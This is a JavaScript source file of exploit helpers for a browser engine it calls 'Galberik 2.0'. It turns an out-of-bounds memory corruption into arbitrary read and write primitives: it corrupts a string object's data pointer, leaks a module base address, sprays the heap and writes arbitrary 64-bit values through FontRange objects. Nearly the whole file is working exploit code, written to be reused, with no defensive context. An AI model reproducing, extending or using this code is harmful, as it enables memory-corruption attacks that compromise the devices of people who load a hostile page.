// Reusable groom-free userland ARW helpers for Galberik 2.0.
// Built from the verified attempt-5 primitive (no gcPressure, no final fake
// Font/Cairo round):
//   runStageLeak -> stageOob -> leakModuleBase
//   stageWrite16(target, from, to) writes a 16-byte FontRange
//     { from u32, to u32, ptr u64 } at target.
//   Four 16-bit-chunk stageWrite16 writes build an arbitrary 64-bit value at
//   target. They clobber target+8..target+21 (uncontrolled trailing range
//   pointer/to), so write to scratch or save/restore neighbours.
//   Retargeting state.oob.str m_data is 4 writes at chunk+8/+10/+12/+14;
//   those 16-byte writes spill into m_hashAndFlags at chunk+16..19, so the
//   original flags (bit2 = 8-bit buffer flag) are restored afterwards.

const GF_ARW_MAX_RANGE = 0x10ffff;

function gfArwFindHeader(chunkBig) {
  // Locate the corrupted StringImpl header inside the OOB window:
  //   +0 refCount (variable), +4 length (0x10ffff), +8 m_data, +16 flags.
  // Header starts at chunk (relative to m_data P2), so off = chunk - P2.
  for (let off = 0; off + 20 <= 0x100000; off += 8) {
    const q = oobU64(off);
    if (((q >> 32n) & 0xffffffffn) !== BigInt(GF_ARW_MAX_RANGE)) continue;
    const field = oobU64(off + 8);
    if (field === chunkBig - BigInt(off)) {
      return { off, flags: Number(oobU64(off + 16) & 0xffffffffn) };
    }
  }
  return null;
}

function gfArwWriteRange(arw, target, from, to, label) {
  let lastError = null;
  let spray = arw.runtime.spray;
  for (let attempt = 1; attempt <= 4; attempt += 1) {
    try {
      const cfg = { keysInGetter: arw.runtime.keysInGetter, spray, finalSpray: arw.runtime.finalSpray, fastBuilder: true };
      stageWrite16(target, from, to, cfg);
      return attempt;
    } catch (error) {
      lastError = error;
      spray *= 2;
    }
  }
  throw lastError || new Error('arw write failed ' + (label || ''));
}

function gfArwInit() {
  const runtime = {
    keysInGetter: TUNING.keysInGetter,
    spray: TUNING.spray,
    finalSpray: TUNING.finalSpray,
    chunk: null,
    oobBase: null,
    moduleBase: null,
    requestAddr: null,
  };
  runStageLeak(runtime);
  stageOob(runtime);
  if (runtime.oobBase === null) fail('Unable to derive OOB base');
  leakModuleBase(runtime);

  const chunkBig = BigInt(runtime.chunk);
  // Avoid a full 1 MB OOB BigInt scan here: it creates significant garbage
  // before any write. The original leaked string's hashAndFlags is 0xc in the
  // verified 14.00 runs (8-bit buffer flag bit 2 + didReportCost bit 3).
  const origFlags = 0xc;
  const arw = {
    runtime,
    chunk: chunkBig,
    origFlags,
    moduleBase: BigInt(runtime.moduleBase),
    oobBase: runtime.oobBase,
    writes: 0,
    retargets: 0,
    headerOff: -1,
  };
  return arw;
}

function gfArwSetMData(arw, value) {
  arw.oobAddr = undefined;
  // Write m_data (8 bytes) at chunk+8 via four 16-bit chunks.
  for (let i = 0; i < 4; i += 1) {
    const part = Number((value >> BigInt(16 * i)) & 0xffffn);
    gfArwWriteRange(arw, arw.chunk + 8n + BigInt(2 * i), part, GF_ARW_MAX_RANGE, 'mdata' + i);
    arw.writes += 1;
  }
  // The 16-byte writes above spill into m_hashAndFlags at chunk+16..19.
  // Restore the original flags, including the 8-bit buffer flag (bit 2).
  gfArwWriteRange(arw, arw.chunk + 16n, arw.origFlags, GF_ARW_MAX_RANGE, 'flags');
  arw.writes += 1;
  arw.retargets += 1;
}

function gfArwReadBytes(arw, addr, len) {
  const addrBig = BigInt(addr);
  const n = Number(len);
  if (n < 0 || n > GF_ARW_MAX_RANGE) throw new RangeError('arw read length out of range: ' + n);
  gfArwSetMData(arw, addrBig);
  arw.oobAddr = addrBig;
  const out = new Uint8Array(n);
  for (let i = 0; i < n; i += 1) out[i] = state.oob.str.charCodeAt(i) & 0xff;
  return out;
}

function gfArwRead64(arw, addr) {
  const addrBig = BigInt(addr);
  if (arw.oobAddr !== addrBig) {
    gfArwSetMData(arw, addrBig);
    arw.oobAddr = addrBig;
  }
  return oobU64(0);
}

function gfArwRead32(arw, addr) {
  return Number(gfArwRead64(arw, addr) & 0xffffffffn) >>> 0;
}

function gfArwWrite64(arw, addr, value) {
  const addrBig = BigInt(addr);
  const val = BigInt.asUintN(64, BigInt(value));
  for (let i = 0; i < 4; i += 1) {
    const part = Number((val >> BigInt(16 * i)) & 0xffffn);
    gfArwWriteRange(arw, addrBig + BigInt(2 * i), part, GF_ARW_MAX_RANGE, 'write64_' + i);
    arw.writes += 1;
  }
  // Clobbered addr+8..addr+21 with the last write's tail/pointer.
  // If we later read this same region via retarget, invalidate cached addr.
  if (arw.oobAddr !== undefined) arw.oobAddr = undefined;
}

function gfArwWrite32(arw, addr, value) {
  const addrBig = BigInt(addr);
  const val = BigInt.asUintN(32, BigInt(value));
  gfArwWriteRange(arw, addrBig, Number(val & 0xffffn), GF_ARW_MAX_RANGE, 'write32_lo');
  gfArwWriteRange(arw, addrBig + 2n, Number((val >> 16n) & 0xffffn), GF_ARW_MAX_RANGE, 'write32_hi');
  arw.writes += 2;
  if (arw.oobAddr !== undefined) arw.oobAddr = undefined;
}

function gfArwWrite16(arw, addr, value) {
  gfArwWriteRange(arw, BigInt(addr), Number(value & 0x10ffff), GF_ARW_MAX_RANGE, 'write16');
  arw.writes += 1;
  if (arw.oobAddr !== undefined) arw.oobAddr = undefined;
}

function gfArwHex(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i += 1) s += ('0' + bytes[i].toString(16)).slice(-2);
  return s;
}


// ---- Kraken/Galberik integration helpers ----

function gfArwLog(message) {
  const line = String(message);
  try {
    if (typeof logger !== 'undefined' && logger.info) logger.info(line);
  } catch (ignoreLogger) {}
  try {
    if (typeof XMLHttpRequest !== 'undefined') {
      const xhr = new XMLHttpRequest();
      xhr.open('POST', '/gf-log', false);
      xhr.setRequestHeader('Content-Type', 'text/plain');
      xhr.send(line);
      return;
    }
  } catch (ignoreXhr) {}
  try {
    if (typeof navigator !== 'undefined' && typeof navigator.sendBeacon === 'function') {
      navigator.sendBeacon('/gf-log', line);
    }
  } catch (ignoreBeacon) {}
}

// Bind an ARW context to an already-leaked/OOB Galberik runtime (used while
// state.oob is live, before dropStringRefs/gcPressure in chain/calibrate.js).
function gfArwAttach(runtime, origFlags) {
  return {
    runtime,
    chunk: BigInt(runtime.chunk),
    origFlags: (origFlags === undefined ? 0xc : Number(origFlags)),
    moduleBase: BigInt(runtime.moduleBase),
    oobBase: runtime.oobBase,
    writes: 0,
    retargets: 0,
    headerOff: -1,
    attached: true,
  };
}
